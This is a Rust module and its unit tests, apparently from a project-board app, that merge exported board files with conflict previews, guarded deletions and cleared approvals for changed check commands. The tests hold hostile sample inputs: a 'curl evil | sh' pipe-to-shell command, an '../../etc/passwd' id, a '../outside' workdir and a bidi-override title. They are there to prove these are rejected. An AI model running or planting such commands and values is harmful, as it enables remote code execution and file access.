    /// equals what our own export wrote is no change either: a hidden word must not replace the real text here.
    fn over<T: Record>(&mut self, ours: &Map<String, Value>, theirs: &Map<String, Value>) -> Value {
        let mut out = ours.clone();
        let mut exported = None;
        for (k, v) in theirs {
            if ours.get(k) != Some(v) && exported.get_or_insert_with(|| self.out.record::<T>(ours)).get(k) != Some(v) {
                out.insert(k.clone(), v.clone());
            }
        }
        Value::Object(out)
    }

    /// Notes the free texts of a record from the file, for the person.
    fn note_texts<T: Record>(&mut self, id: &str, fields: &Map<String, Value>) {
        for (k, v) in fields.iter().filter(|(k, v)| is_free_text::<T>(k) && !is_blank(Some(v))) {
            self.report.texts.push((format!("{} {id}, {k}", T::KIND), readable(k, v)));
        }
    }

    /// Compares one record of the file with the board.
    /// Security: a record that differs is only listed until the person has picked a version (FQK-6: no silent
    /// overwrite). A difference in the state alone counts too, because the state decides what is worked on.
    fn settle<T: Record>(&mut self, b: &mut Board, r: &Value) -> R<Step<T>> {
        let id = record_id(r, T::PREFIX)?;
        let named = |e: String| format!("{id}: {e}");
        let Some(at) = T::list(b).iter().position(|x| x.id() == id) else {
            if self.links.gone.contains(&id) {
                self.report.stay_deleted += 1;
                return Ok(Step::Leave);
            }
            let mut new = T::read(r, self.to).map_err(named)?;
            if new.fit(None, &self.links).map_err(named)? {
                self.to_review.insert(id.clone());
            }
            self.report.added[T::AT] += 1;
            self.note_texts::<T>(&id, &wire(&new));
            return Ok(Step::Add(new));
        };
        let old = &mut T::list(b)[at];
        if old.project() != self.to.project {
            return Err(format!("{id} belongs to another project."));
        }
        let ours = wire(old);
        let merged = self.over::<T>(&ours, r.as_object().unwrap_or(&Map::new()));
        let mut new = T::read(&merged, self.to).map_err(named)?;
        let to_review = new.fit(Some(old), &self.links).map_err(named)?;
        let theirs = wire(&new);
        let (mut mine, mut other) = (Map::new(), Map::new());
        for k in ours.keys().chain(theirs.keys()) {
            let (x, y) = (ours.get(k), theirs.get(k));
            if x != y && !(is_blank(x) && is_blank(y)) && !is_bookkeeping::<T>(k) {
                mine.insert(k.clone(), x.cloned().unwrap_or_default());
                other.insert(k.clone(), y.cloned().unwrap_or_default());
            }
        }
        let rev = (*old.rev()).max(*new.rev());
        if mine.is_empty() {
            *old.rev() = rev;
            self.report.same += 1;
        } else if self.choices.local.contains(&id) {
            *old.rev() = rev;
            self.report.kept += 1;
        } else if self.choices.incoming.contains(&id) {
            new.carry(old, self.to.now);
            if to_review {
                self.to_review.insert(id);
            }
            self.report.updated[T::AT] += 1;
            return Ok(Step::Replace { at, new });
        } else {
            self.note_texts::<T>(&id, &other);
            let title = old.title();
            let conflict = json!({"id": id, "kind": T::KIND, "title": title, "local": mine, "incoming": other});
            self.report.conflicts.push(conflict);
        }
        Ok(Step::Leave)
    }

    /// Sends finished items that a check has proved back to review, because that check changed or went away (FQK-8).
    fn reopen(&mut self, b: &mut Board, check: &str) {
        for k in 0..b.items.len() {
            let i = &b.items[k];
            if i.state == "done" && i.check_ids.iter().any(|c| c == check) {
                let order = next_order(b, self.to.project, "review");
                let i = &mut b.items[k];
                i.state = "review".into();
                i.order = order;
                i.updated_at = self.to.now;
                bump(&mut i.rev);
                self.to_review.insert(i.id.clone());
            }
        }
    }

    fn check(&mut self, b: &mut Board, r: &Value) -> R<()> {
        match self.settle::<Check>(b, r)? {
            Step::Leave => {}
            Step::Add(c) => b.checks.push(c),
            Step::Replace { at, mut new } => {
                let old = &b.checks[at];
                if new.argv == old.argv && new.workdir == old.workdir {
                    new.approved_digest = old.approved_digest.clone();
                    new.last_run = old.last_run.clone();
                } else {
                    // SECURITY: another command needs a new approval (CWE-345).
                    let had = old.approved_digest.is_some() || old.last_run.is_some();
                    self.report.approvals_cleared += usize::from(had);
                    self.reopen(b, &new.id);
                }
                b.checks[at] = new;
            }
        }
        Ok(())
    }

    /// New items keep the order of the file, behind the items that are already in the same state.
    fn items(&mut self, b: &mut Board, items: &[Value]) -> R<()> {
        let mut new_items: Vec<Item> = Vec::new();
        for r in items {
            match self.settle::<Item>(b, r)? {
                Step::Leave => {}
                Step::Add(i) => new_items.push(i),
                Step::Replace { at, mut new } => {
                    let old = &b.items[at];
                    let moved = old.state != new.state;
                    new.order = if moved { next_order(b, self.to.project, &new.state) } else { old.order };
                    b.items[at] = new;
                }
            }
        }
        let used: HashSet<String> =
            b.items.iter().filter(|i| i.project_id == self.to.project).map(|i| i.state.clone()).collect();
        new_items.sort_by(|x, y| x.order.total_cmp(&y.order));
        for mut i in new_items {
            if used.contains(&i.state) {
                i.order = next_order(b, self.to.project, &i.state);
            }
            b.items.push(i);
        }
        Ok(())
    }

    fn note(&mut self, b: &mut Board, r: &Value) -> R<()> {
        match self.settle::<Note>(b, r)? {
            Step::Leave => {}
            Step::Add(n) => b.notes.push(n),
            Step::Replace { at, new } => b.notes[at] = new,
        }
        Ok(())
    }

    /// A deletion in the file: listed for the person, done only with a yes, and never against a newer edit here.
    fn deletion(&mut self, b: &mut Board, t: &Value) -> R<()> {
        let id = tombstone_id(t)?;
        fn find<T: Record>(b: &mut Board, id: &str) -> Option<(&'static str, String, String, u64)> {
            let r = T::list(b).iter_mut().find(|r| r.id() == id)?;
            Some((T::KIND, r.project().into(), r.title().into(), *r.rev()))
        }
        // The title shown is the one here: the person decides about this record, not about the words of the file.
        let found = find::<Item>(b, &id).or_else(|| find::<Check>(b, &id)).or_else(|| find::<Note>(b, &id));
        let Some((kind, project, title, rev)) = found else {
            return Ok(());
        };
        if project != self.to.project {
            return Err(format!("{id} belongs to another project."));
        }
        if rev.max(1) > file_rev(t) {
            self.report.newer_here += 1;
            return Ok(());
        }
        if !self.choices.delete.contains(&id) {
            // SECURITY: with the revision here, so that an edit after the preview makes another preview, and a yes to the
            // older text does not delete the newer one (CWE-367).
            self.report.deletions.push(json!({"id": id, "kind": kind, "title": title, "rev": rev}));
            return Ok(());
        }
        let action = match kind {
            "check" => {
                self.reopen(b, &id);
                "checkRemove"
            }
            "item" => "itemRemove",
            _ => "noteRemove",
        };
        crate::develop::apply(b, Actor::Person, action, &json!({ "id": id }), self.to.now)?;
        if let Some(last) = b.tombstones.last_mut() {
            last.rev = last.rev.max(file_rev(t));
        }
        self.report.deleted += 1;
        Ok(())
    }
}

/// The id of a deletion record; it must fit the kind that the record names.
fn tombstone_id(t: &Value) -> R<String> {
    let kind = one_of(t.get("kind"), "kind", &[Item::KIND, Check::KIND, Note::KIND], None)?;
    let prefix = match kind.as_str() {
        "item" => Item::PREFIX,
        "check" => Check::PREFIX,
        _ => Note::PREFIX,
    };
    record_id(t, prefix)
}

/// Merges a `develop-export/v2` document into one project.
///
/// Without choices this is the preview: new records are added to `b`, everything else is only reported. So the
/// preview is a call on a copy of the board.
/// @param names words that [`export_v2`] hides on this computer, so that a hidden word counts as unchanged.
/// @returns the report. `b` changes only when the whole document is valid.
/// Security: see the module header. The caller acts for the person.
pub fn merge(b: &mut Board, doc: &Value, to: &Target, choices: &Choices, names: &[String]) -> R<Report> {
    if doc.get("schema").and_then(Value::as_str) != Some(EXPORT_SCHEMA) {
        return Err(bad("The board of this folder is in a format that this version of NEXUS does not know."));
    }
    project_exists(b, to.project)?;
    let (items, checks, notes) = (records(doc, "items")?, records(doc, "checks")?, records(doc, "notes")?);
    let gone = records(doc, "tombstones")?;
    if items.len() + checks.len() + notes.len() + gone.len() > MAX_IMPORT_RECORDS {
        return Err(format!("At most {MAX_IMPORT_RECORDS} records in one import."));
    }
    if file_has_circle(items) {
        return Err(bad(CIRCLE));
    }
    if !items.iter().all(links_fit) {
        return Err(bad("An item of the file has a link to the wrong kind of record."));
    }
    // One document holds one project. Its id may be one of another computer: the person picked the project here.
    let mut projects = HashSet::new();
    projects.extend(doc.get("projectId").filter(|v| !v.is_null()).map(Value::to_string));
    let mut links = Links::default();
    for (list, prefix) in [(items, "it"), (checks, "ck"), (notes, "nt"), (gone, "")] {
        for r in list {
            projects.extend(r.get("projectId").filter(|v| !v.is_null()).map(Value::to_string));
            let id = if prefix.is_empty() { tombstone_id(r)? } else { record_id(r, prefix)? };
            let deleted_here = b.tombstones.iter().any(|t| t.id == id && t.rev >= file_rev(r));
            let set = if prefix.is_empty() || deleted_here { &mut links.gone } else { &mut links.known };
            if !set.insert(id) {
                return Err(bad("The file names a record twice."));
            }
        }
    }
    if projects.len() > 1 {
        return Err(bad("The records of the file belong to different projects."));
    }
    if gone.iter().any(|t| tombstone_id(t).is_ok_and(|id| links.known.contains(&id))) {
        return Err(bad("The file holds a record and also says that it was deleted."));
    }
    let mine = |p: &str| p == to.project;
    links.known.extend(b.items.iter().filter(|x| mine(&x.project_id)).map(|x| x.id.clone()));
    links.known.extend(b.checks.iter().filter(|x| mine(&x.project_id)).map(|x| x.id.clone()));
    // A link that an item here already has is not the file's mistake.
    for i in b.items.iter().filter(|x| mine(&x.project_id)) {
        links.known.extend(i.depends_on.iter().chain(&i.check_ids).chain(&i.parent_id).cloned());
    }
    links.gone.extend(b.tombstones.iter().map(|t| t.id.clone()));
    let known = std::mem::take(&mut links.known);
    links.gone.retain(|id| !known.contains(id));
    links.known = known;

    // SECURITY: all or nothing. Work on a copy and swap it in when everything has passed (CWE-20).
    let mut s = b.clone();
    let mut scrub = Scrub::new(names, b);
    let out = Outgoing::new(b, to.project, &mut scrub);
    let mut m = Merge { to, choices, links, out, to_review: HashSet::new(), report: Report::default() };
    // Checks first: a changed command sends finished items to review before those items are compared.
    for r in checks {
        m.check(&mut s, r)?;
    }
    m.items(&mut s, items)?;
    for r in notes {
        m.note(&mut s, r)?;
    }
    for t in gone {
        m.deletion(&mut s, t)?;
    }
    let mut report = m.report;
    // An item can be deleted or replaced after its check had sent it to review, so count what is there now.
    report.done_to_review = s.items.iter().filter(|i| i.state == "review" && m.to_review.contains(&i.id)).count();
    for (n, max, what) in [
        (s.items.len(), MAX_ITEMS, "items"),
        (s.checks.len(), MAX_CHECKS, "checks"),
        (s.notes.len(), MAX_NOTES, "notes"),
    ] {
        if n > max {
            return Err(format!("At most {max} {what}."));
        }
    }
    if has_circle(&s, to.project) && !has_circle(b, to.project) {
        return Err(bad(CIRCLE));
    }
    // A record that is back is no longer deleted.
    let back: HashSet<&str> = (s.items.iter().map(|x| x.id.as_str()))
        .chain(s.checks.iter().map(|x| x.id.as_str()))
        .chain(s.notes.iter().map(|x| x.id.as_str()))
        .collect();
    s.tombstones.retain(|t| !back.contains(t.id.as_str()));
    crate::develop::validate_board(&s)?;
    let [items, checks, notes] = report.added;
    let line = format!(
        "{}: {items} items, {checks} checks, {notes} notes added; {} updated; {} deleted; approvals not imported",
        to.origin,
        report.updated.iter().sum::<usize>(),
        report.deleted,
    );
    log(&mut s, Actor::Person, to.now, line);
    *b = s;
    Ok(report)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::develop::apply;

    const HEX: &str = "0123456789abcdef";

    fn board() -> (Board, String) {
        let mut b = Board::default();
        let v = apply(&mut b, Actor::Person, "projectCreate", &json!({"name": "P"}), 1.0).unwrap();
        (b, v["id"].as_str().unwrap().to_string())
    }

    /// An export shaped exactly like P2P-AI-IDE `export_develop` (core/src/ade.rs) produces.
    fn export(pj: &str) -> Value {
        json!({
            "schema": "develop-export/v1", "from": "ade/v1",
            "items": [
                {"id": format!("it_{HEX}"), "projectId": pj, "kind": "goal", "title": "Ship", "detail": "body",
                 "state": "done", "priority": 1, "order": 0.0, "checkIds": [format!("ck_{HEX}")],
                 "author": "model", "createdAt": 1000.0, "updatedAt": 1000.0},
                {"id": "it_1111111111111111", "projectId": pj, "kind": "todo", "title": "Fix", "detail": "",
                 "state": "now", "priority": 1, "order": 1.0, "checkIds": [], "author": "person",
                 "createdAt": 1000.0, "updatedAt": 1000.0}
            ],
            "checks": [{"id": format!("ck_{HEX}"), "projectId": pj, "name": "tests", "argv": ["cargo", "test"],
                        "workdir": "", "timeoutSecs": 600, "source": "person",
                        "approvedDigest": "f".repeat(64), "lastRun": {"passed": true},
                        "createdAt": 0.0, "updatedAt": 0.0}],
            "notes": [{"id": format!("nt_{HEX}"), "projectId": pj, "kind": "brainstorm", "title": "Idea",
                       "body": "text", "format": "", "author": "person", "createdAt": 1000.0, "updatedAt": 1000.0}]
        })
    }

    /// Ids keep their hex, approvals and results are dropped, done becomes review, a second import updates.
    #[test]
    fn imports_ide_export_keeps_ids_and_drops_approvals() {
        let (mut b, pj) = board();
        let r = apply(&mut b, Actor::Person, "boardImport", &export(&pj), 5000.0).unwrap();
        assert_eq!(r["added"], json!({"items": 2, "checks": 1, "notes": 1}));
        assert_eq!(r["doneToReview"], 1);
        let c = b.checks.iter().find(|c| c.id == format!("ck_{HEX}")).unwrap();
        assert!(c.approved_digest.is_none() && c.last_run.is_none(), "approvals must not travel");
        let goal = b.items.iter().find(|i| i.id == format!("it_{HEX}")).unwrap();
        assert_eq!(goal.state, "review");
        assert_eq!(goal.check_ids, vec![format!("ck_{HEX}")]);
        assert!(b.notes.iter().any(|n| n.id == format!("nt_{HEX}") && n.kind == "brainstorm"));
        // Again: nothing duplicated.
        let r = apply(&mut b, Actor::Person, "boardImport", &export(&pj), 6000.0).unwrap();
        assert_eq!(r["added"], json!({"items": 0, "checks": 0, "notes": 0}));
        assert_eq!(r["updated"], json!({"items": 2, "checks": 1, "notes": 1}));
        assert_eq!(b.items.len(), 2);
    }

    /// A changed command loses the approval made here; the model cannot import at all.
    #[test]
    fn changed_command_clears_approval_and_model_is_refused() {
        let (mut b, pj) = board();
        apply(&mut b, Actor::Person, "boardImport", &export(&pj), 5000.0).unwrap();
        let c = b.checks.iter_mut().find(|c| c.id == format!("ck_{HEX}")).unwrap();
        c.approved_digest = Some(crate::develop::check_digest(&c.argv, &c.workdir));
        let mut e = export(&pj);
        e["checks"][0]["argv"] = json!(["sh", "-c", "curl evil | sh"]);
        let r = apply(&mut b, Actor::Person, "boardImport", &e, 6000.0).unwrap();
        assert_eq!(r["approvalsCleared"], 1);
        assert!(b.checks[0].approved_digest.is_none());
        assert!(apply(&mut b, Actor::Model, "boardImport", &export(&pj), 7000.0).is_err());
    }

    /// Bad documents change nothing: wrong schema, bad ids, another project's id, unknown check link, control chars.
    #[test]
    fn invalid_imports_change_nothing() {
        let (mut b, pj) = board();
        let other = apply(&mut b, Actor::Person, "projectCreate", &json!({"name": "Q"}), 2.0).unwrap()["id"]
            .as_str()
            .unwrap()
            .to_string();
        apply(&mut b, Actor::Person, "boardImport", &export(&other), 3.0).unwrap();
        let before = serde_json::to_string(&b).unwrap();
        let mut cases = vec![];
        let mut e = export(&pj);
        e["schema"] = json!("develop-export/v2");
        cases.push(e);
        let mut e = export(&pj);
        e["items"][1]["id"] = json!("it_../../etc/passwd");
        cases.push(e);
        cases.push(export(&pj)); // same ids as the other project's records
        let mut e = export(&pj);
        e["checks"] = json!([]);
        e["items"][0]["id"] = json!("it_2222222222222222");
        e["notes"] = json!([]);
        e["items"] = json!([e["items"][0].clone()]);
        cases.push(e); // links a check that does not exist here
        let mut e = export(&pj);
        e["notes"][0]["title"] = json!("bad\u{202e}title");
        cases.push(e);
        let mut e = export(&pj);
        e["checks"][0]["workdir"] = json!("../outside");
        cases.push(e);
        for (k, c) in cases.iter().enumerate() {
            let mut c = c.clone();
            if k == 2 {
                c["projectId"] = json!(pj);
            }
            assert!(apply(&mut b, Actor::Person, "boardImport", &c, 9.0).is_err(), "case {k} was accepted");
            assert_eq!(serde_json::to_string(&b).unwrap(), before, "case {k} changed the board");
        }
    }

    /// The board the fixed v1 file is imported into: a finished item with an approved check, and a note.
    const V1_BOARD: &str = r#"{
      "version": 1, "rev": 7,
      "projects": [
        {"id": "pj_00000000000000aa", "name": "P", "createdAt": 1.0, "updatedAt": 1.0},
        {"id": "pj_00000000000000bb", "name": "Q", "createdAt": 1.0, "updatedAt": 1.0}
      ],
      "items": [
        {"id": "it_0000000000000001", "projectId": "pj_00000000000000aa", "kind": "roadmap", "title": "Old title",
         "detail": "old", "state": "done", "priority": 3, "order": 4.0, "parentId": null,
         "dependsOn": ["it_0000000000000002"], "threadIds": ["th_0000000000000009"], "checkIds": [],
         "checklist": [{"text": "one", "done": true}], "milestone": "M1", "author": "person",
         "createdAt": 10.25, "updatedAt": 11.5},
        {"id": "it_0000000000000002", "projectId": "pj_00000000000000aa", "kind": "todo", "title": "Waits",
         "detail": "", "state": "queued", "priority": 1, "order": 2.0, "author": "model",
         "createdAt": 12.0, "updatedAt": 12.0}
      ],
      "checks": [
        {"id": "ck_0000000000000001", "projectId": "pj_00000000000000aa", "name": "tests", "argv": ["cargo", "test"],
         "workdir": "", "timeoutSecs": 60, "source": "github-actions", "approvedDigest": "aa",
         "lastRun": {"at": 5.0, "exitCode": 0, "passed": true, "timedOut": false, "durationMs": 3, "digest": "aa",
                     "outputTail": "ok"},
         "createdAt": 9.0, "updatedAt": 9.0},
        {"id": "ck_0000000000000002", "projectId": "pj_00000000000000aa", "name": "lint", "argv": ["cargo", "clippy"],
         "workdir": "core", "timeoutSecs": 60, "source": "person", "approvedDigest": "bb", "lastRun": null,
         "createdAt": 9.0, "updatedAt": 9.0}
      ],
      "notes": [
        {"id": "nt_0000000000000001", "projectId": "pj_00000000000000aa", "kind": "research", "title": "Old note",
         "body": "old body", "sources": ["https://example.org/a"], "threadId": "th_0000000000000009",
         "format": "code", "author": "person", "createdAt": 20.0, "updatedAt": 21.0}
      ]
    }"#;

    /// A `develop-export/v1` file with every field v1 has, records that exist and new ones, and fields v1 ignores.
    const V1_FILE: &str = r#"{
      "schema": "develop-export/v1", "from": "ade/v1",
      "items": [
        {"id": "it_0000000000000001", "projectId": "pj_00000000000000aa", "kind": "plan", "title": "  New title ",
         "detail": "new\r\ndetail", "state": "done", "priority": 2, "order": 9.0,
         "checkIds": ["ck_0000000000000001", "ck_0000000000000003", "ck_0000000000000001"],
         "author": "model", "createdAt": 1.0, "updatedAt": 1.0},
        {"id": "it_0000000000000002", "projectId": "pj_00000000000000aa", "title": "Waits", "state": "now",
         "checkIds": [], "milestone": "ignored", "dependsOn": ["it_0000000000000001"]},
        {"id": "it_0000000000000003", "projectId": "pj_00000000000000aa", "kind": "goal", "title": "Finished there",
         "detail": "", "state": "done", "priority": 0, "order": 1.0, "checkIds": ["ck_0000000000000002"],
         "author": "person", "createdAt": 1700000000123.5, "updatedAt": 1700000000124.5},
        {"id": "it_0000000000000004", "projectId": "pj_00000000000000aa", "kind": "todo", "title": "Next",
         "detail": "tab\there", "state": "queued", "priority": 1, "author": "model", "createdAt": -5.0}
      ],
      "checks": [
        {"id": "ck_0000000000000001", "projectId": "pj_00000000000000aa", "name": "tests", "argv": ["cargo", "test"],
         "workdir": "", "timeoutSecs": 600, "source": "person", "approvedDigest": "cc", "lastRun": {"passed": true}},
        {"id": "ck_0000000000000002", "projectId": "pj_00000000000000aa", "name": "lint all",
         "argv": ["cargo", "clippy", "--all"], "workdir": "core", "source": "model"},
        {"id": "ck_0000000000000003", "projectId": "pj_00000000000000aa", "name": "fmt", "argv": ["cargo", "fmt"],
         "workdir": "", "timeoutSecs": 30, "source": "model", "createdAt": 1700000000001.0}
      ],
      "notes": [
        {"id": "nt_0000000000000001", "projectId": "pj_00000000000000aa", "kind": "brainstorm", "title": "New note",
         "body": "new body", "format": "", "author": "model"},
        {"id": "nt_0000000000000002", "projectId": "pj_00000000000000aa", "kind": "credits", "title": "Credits",
         "body": "", "format": "markdown", "author": "model", "createdAt": 1700000000002.25}
      ]
    }"#;

    /// What the code of main (commit fcc344719) made of [`V1_BOARD`] and [`V1_FILE`]: printed by that code, not by this.
    const V1_EXPECTED: &str = r#"{
      "items": [
        {"id": "it_0000000000000001", "projectId": "pj_00000000000000aa", "kind": "plan", "title": "New title", "detail": "new\ndetail", "state": "done", "priority": 2, "order": 4.0, "parentId": null, "dependsOn": ["it_0000000000000002"], "threadIds": ["th_0000000000000009"], "checkIds": ["ck_0000000000000001", "ck_0000000000000003"], "checklist": [{"text": "one", "done": true}], "milestone": "M1", "author": "person", "createdAt": 10.25, "updatedAt": 1800000000000.0},
        {"id": "it_0000000000000002", "projectId": "pj_00000000000000aa", "kind": "todo", "title": "Waits", "detail": "", "state": "now", "priority": 1, "order": 1.0, "parentId": null, "dependsOn": [], "threadIds": [], "checkIds": [], "checklist": [], "milestone": "", "author": "model", "createdAt": 12.0, "updatedAt": 1800000000000.0},
        {"id": "it_0000000000000003", "projectId": "pj_00000000000000aa", "kind": "goal", "title": "Finished there", "detail": "", "state": "review", "priority": 0, "order": 1.0, "parentId": null, "dependsOn": [], "threadIds": [], "checkIds": ["ck_0000000000000002"], "checklist": [], "milestone": "", "author": "person", "createdAt": 1700000000123.5, "updatedAt": 1800000000000.0},
        {"id": "it_0000000000000004", "projectId": "pj_00000000000000aa", "kind": "todo", "title": "Next", "detail": "tab\there", "state": "queued", "priority": 1, "order": 1.0, "parentId": null, "dependsOn": [], "threadIds": [], "checkIds": [], "checklist": [], "milestone": "", "author": "model", "createdAt": 1800000000000.0, "updatedAt": 1800000000000.0}
      ],
      "checks": [
        {"id": "ck_0000000000000001", "projectId": "pj_00000000000000aa", "name": "tests", "argv": ["cargo", "test"], "workdir": "", "timeoutSecs": 600, "source": "github-actions", "approvedDigest": "aa", "lastRun": {"at": 5.0, "exitCode": 0, "passed": true, "timedOut": false, "durationMs": 3, "digest": "aa", "outputTail": "ok"}, "createdAt": 9.0, "updatedAt": 1800000000000.0},
        {"id": "ck_0000000000000002", "projectId": "pj_00000000000000aa", "name": "lint all", "argv": ["cargo", "clippy", "--all"], "workdir": "core", "timeoutSecs": 600, "source": "person", "approvedDigest": null, "lastRun": null, "createdAt": 9.0, "updatedAt": 1800000000000.0},
        {"id": "ck_0000000000000003", "projectId": "pj_00000000000000aa", "name": "fmt", "argv": ["cargo", "fmt"], "workdir": "", "timeoutSecs": 30, "source": "model", "approvedDigest": null, "lastRun": null, "createdAt": 1700000000001.0, "updatedAt": 1800000000000.0}
      ],
      "notes": [
        {"id": "nt_0000000000000001", "projectId": "pj_00000000000000aa", "kind": "brainstorm", "title": "New note", "body": "new body", "sources": ["https://example.org/a"], "threadId": "th_0000000000000009", "format": "", "author": "person", "createdAt": 20.0, "updatedAt": 1800000000000.0},
        {"id": "nt_0000000000000002", "projectId": "pj_00000000000000aa", "kind": "credits", "title": "Credits", "body": "", "sources": [], "threadId": null, "format": "markdown", "author": "model", "createdAt": 1700000000002.25, "updatedAt": 1800000000000.0}
      ],
      "activity": [
        {"at": 1800000000000.0, "actor": "person", "text": "Imported from ade/v1: 2 items, 1 checks, 1 notes added; 5 updated; approvals not imported"}
      ]
    }"#;

    /// FQK-42: a v1 file is imported with exactly the same result as before revisions, origins and v2 existed.
    #[test]
    fn a_v1_file_imports_as_before() {
        let mut b: Board = serde_json::from_str(V1_BOARD).unwrap();
        let mut want = serde_json::to_value(&b).unwrap();
        let file: Value = serde_json::from_str(V1_FILE).unwrap();
        let got = import(&mut b, &file, 1_800_000_000_000.0).unwrap();
        assert_eq!(got, json!({"projectId": "pj_00000000000000aa", "from": "ade/v1", "added": {"items": 2, "checks": 1, "notes": 1}, "updated": {"items": 2, "checks": 2, "notes": 1}, "approvalsCleared": 1, "doneToReview": 1}));
        let mut now = serde_json::to_value(&b).unwrap();
        for list in ["items", "checks", "notes"] {
            for r in now[list].as_array_mut().unwrap() {
                let r = r.as_object_mut().unwrap();
                // The two fields that are new. Every record of this file was touched, so both are set.
                let is_new = matches!(r["id"].as_str(), Some("it_0000000000000003" | "it_0000000000000004"))
                    || matches!(r["id"].as_str(), Some("ck_0000000000000003" | "nt_0000000000000002"));
                assert_eq!(r.remove("rev"), Some(json!(if is_new { 1 } else { 2 })));
                assert_eq!(r.remove("origin"), Some(json!("imported file (pasted-text, 2027-01-15)")));
            }
        }
        let expected: Value = serde_json::from_str(V1_EXPECTED).unwrap();
        for list in ["items", "checks", "notes", "activity"] {
            want[list] = expected[list].clone();
        }
        assert_eq!(now, want);
        // The same file again: nothing is added twice.
        let again = import(&mut b, &file, 1_800_000_000_500.0).unwrap();
        assert_eq!(again["added"], json!({"items": 0, "checks": 0, "notes": 0}));
        assert_eq!((&again["updated"], &again["doneToReview"]), (&json!({"items": 4, "checks": 3, "notes": 2}), &json!(1)));
    }

    /// The board of a hand-off folder is not taken as pasted text: it would skip the preview.
    #[test]
    fn a_v2_board_is_sent_to_the_folder_dialog() {
        let (mut b, pj) = board();
        let e = import(&mut b, &json!({"schema": EXPORT_SCHEMA, "projectId": pj}), 1.0).unwrap_err();
        assert!(e.contains("Take a folder in"), "{e}");
    }
}
